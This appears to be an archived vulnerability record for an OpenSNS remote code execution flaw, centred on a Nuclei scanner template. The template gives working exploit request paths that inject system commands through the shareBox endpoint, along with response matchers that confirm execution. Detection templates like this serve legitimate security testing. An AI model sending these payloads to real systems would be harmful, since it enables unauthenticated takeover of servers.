---
title: 'opensns-rce: OpenSNS - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenSNS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opensns-rce.yaml
biupoc_url: https://poc.biu.life/ti/yYKjaPtgRWhLGMLNY_PqOWqAUmANGrW30f2K7NSOlkdLQKapkex6W5rWe5Ekiligk52rsXY7SS0iAToKWs6fTQVj
references:
- https://idocdown.com/app/articles/blogs/detail/423
- https://seventeenman.github.io/blog/2021-10-15.html
- https://idocdown.com/app/articles/blogs/detail/420
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opensns-rce.yaml
- http://cn-sec.com/archives/tag/opensns
---

# opensns-rce: OpenSNS - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yYKjaPtgRWhLGMLNY_PqOWqAUmANGrW30f2K7NSOlkdLQKapkex6W5rWe5Ekiligk52rsXY7SS0iAToKWs6fTQVj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenSNS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenSNS allows remote unauthenticated attackers to execute arbitrary code via the 'shareBox' endpoint.

## PoC

```yaml
id: opensns-rce

info:
  name: OpenSNS - Remote Code Execution
  author: gy741
  severity: critical
  description: |
    OpenSNS allows remote unauthenticated attackers to execute arbitrary code via the 'shareBox' endpoint.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: opensns,rce,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/index.php?s=weibo/Share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[status]=1%26id[method]=Schedule-%3E_validationFieldItem%26id[4]=function%26[6][]=%26id[0]=cmd%26id[1]=assert%26id[args]=cmd=system(ver)'
      - '{{BaseURL}}/index.php?s=weibo/Share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[status]=1%26id[method]=Schedule-%3E_validationFieldItem%26id[4]=function%26[6][]=%26id[0]=cmd%26id[1]=assert%26id[args]=cmd=system(id)'

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=([0-9(a-z)]+)"
          - "Microsoft Windows"
        condition: or

      - type: word
        words:
          - "/Application/"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100dde4a4438a81d5c428e2286629f95be64dd5ee7d74c1a6a9ccc9a259a02f00ed022020417030355369584b3ae95ff0152897d686e3a6e0dafee8acc8c542cfdd3e49:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opensns-rce-opensns-remote-code-execution.yaml`](../../pocs/2025/2025_opensns-rce-opensns-remote-code-execution.yaml)


## 参考链接

- https://idocdown.com/app/articles/blogs/detail/423
- https://seventeenman.github.io/blog/2021-10-15.html
- https://idocdown.com/app/articles/blogs/detail/420
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opensns-rce.yaml
- http://cn-sec.com/archives/tag/opensns
